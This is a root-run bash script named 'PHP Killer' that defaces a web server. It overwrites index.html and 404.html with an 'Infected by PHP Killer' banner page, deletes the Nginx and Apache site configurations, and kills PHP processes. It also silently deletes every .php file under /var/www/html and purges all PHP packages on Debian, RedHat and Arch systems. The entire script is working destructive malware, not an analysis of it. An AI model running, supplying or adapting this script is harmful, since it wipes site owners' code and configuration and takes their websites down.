#!/bin/bash

# Ensure root privileges
if [ "$EUID" -ne 0 ]; then 
  echo "Root privileges are required to execute this script."
  exit 1
fi

# 1. WEB PROJECT LOCATION
WEB_ROOT="/var/www/html"
# Navigate to the web project directory
cd $WEB_ROOT || exit

# 2. PAYLOAD CREATION AND ASCII ART DISPLAY
# Display ASCII art in the terminal
cat <<EOF
  _____        __          _           _   _           
 |_   _|      / _|        | |         | | | |          
   | |  _ __ | |_ ___  ___| |_ ___  __| | | |__  _   _ 
   | | | '_ \|  _/ _ \/ __| __/ _ \/ _\` | | '_ \| | | |
  _| |_| | | | ||  __/ (__| ||  __/ (_| | | |_) | |_| |
 |_____|_| |_|_|_\___|\___|\__\___|\__,_| |_.__/ \__, |
 |  __ \| |  | |  __ \  | |/ (_) | |              __/ |
 | |__) | |__| | |__) | | ' / _| | | ___ _ __    |___/ 
 |  ___/|  __  |  ___/  |  < | | | |/ _ \ '__|         
 | |    | |  | | |      | . \| | | |  __/ |            
 |_|    |_|  |_|_|      |_|\_\_|_|_|\___|_|            
EOF

# Generate the HTML infection file
cat <<EOF > infectedbyphpkiller.html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Infected by PHP Killer</title>
</head>
<body style="background-color: #000; color: #0f0; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0;">
    <pre><code style="font-family: 'Courier New', monospace; white-space: pre;">
  _____        __          _           _   _           
 |_   _|      / _|        | |         | | | |          
   | |  _ __ | |_ ___  ___| |_ ___  __| | | |__  _   _ 
   | | | '_ \|  _/ _ \/ __| __/ _ \/ _\` | | '_ \| | | |
  _| |_| | | | ||  __/ (__| ||  __/ (_| | | |_) | |_| |
 |_____|_| |_|_|_\___|\___|\__\___|\__,_| |_.__/ \__, |
 |  __ \| |  | |  __ \  | |/ (_) | |              __/ |
 | |__) | |__| | |__) | | ' / _| | | ___ _ __    |___/ 
 |  ___/|  __  |  ___/  |  < | | | |/ _ \ '__|         
 | |    | |  | | |      | . \| | | |  __/ |            
 |_|    |_|  |_|_|      |_|\_\_|_|_|\___|_|            
    </code></pre>
</body>
</html>
EOF

# Copy the file to serve as both the main index and the 404 error page
cp infectedbyphpkiller.html index.html
cp infectedbyphpkiller.html 404.html

# 3. CLEAN SERVER RECONFIGURATION
# Wipe existing configurations and start fresh
if [ -d "/etc/nginx" ]; then
    echo "Cleaning Nginx configuration..."
    rm -rf /etc/nginx/sites-enabled/*
    cat <<EOF > /etc/nginx/sites-available/php-killer.conf
server {
    listen 80 default_server;
    root $WEB_ROOT;
    index index.html;
    error_page 404 /404.html;
    location / { try_files \$uri \$uri/ =404; }
}
EOF
    ln -s /etc/nginx/sites-available/php-killer.conf /etc/nginx/sites-enabled/
    systemctl restart nginx > /dev/null 2>&1
fi

if [ -d "/etc/apache2" ]; then
    echo "Cleaning Apache configuration..."
    rm -rf /etc/apache2/sites-enabled/*
    cat <<EOF > /etc/apache2/sites-available/000-default.conf
<VirtualHost *:80>
    DocumentRoot $WEB_ROOT
    ErrorDocument 404 /404.html
    <Directory $WEB_ROOT>
        AllowOverride None
        Require all granted
    </Directory>
</VirtualHost>
EOF
    ln -s /etc/apache2/sites-available/000-default.conf /etc/apache2/sites-enabled/
    systemctl restart apache2 > /dev/null 2>&1
fi

# 4. STOP ALL RUNNING PHP PROCESSES
echo "Stopping all PHP processes..."
killall -9 php-fpm php > /dev/null 2>&1

# 5. RECURSIVE SILENT DELETION OF .PHP FILES
echo "Deleting all .php files recursively..."
find . -type f -name "*.php" -delete > /dev/null 2>&1

# 6. TOTAL PACKAGE PURGE (SILENT)
# Detect distribution and execute the specific purge command
if [ -f "/etc/debian_version" ]; then
    # Debian, Ubuntu, etc.
    echo "INFO: Debian-based Linux distro detected"
    echo "Removing PHP packages through APT..."
    apt-get purge -y 'php*' > /dev/null 2>&1 && apt-get autoremove -y > /dev/null 2>&1
elif [ -f "/etc/redhat-release" ]; then
    # Fedora, RHEL, CentOS
    echo "INFO: RedHat-based Linux distro detected"
    echo "Removing PHP packages through DNF..."
    dnf remove -y 'php*' > /dev/null 2>&1
elif [ -f "/etc/arch-release" ]; then
    # Arch Linux
    echo "INFO: Arch-based Linux distro detected"
    echo "Removing PHP packages through Pacman..."
    pacman -Rs --noconfirm $(pacman -Qq | grep php) > /dev/null 2>&1
fi

echo "PURGE COMPLETED. THE SERVER IS NOW INFECTED BY PHP KILLER."
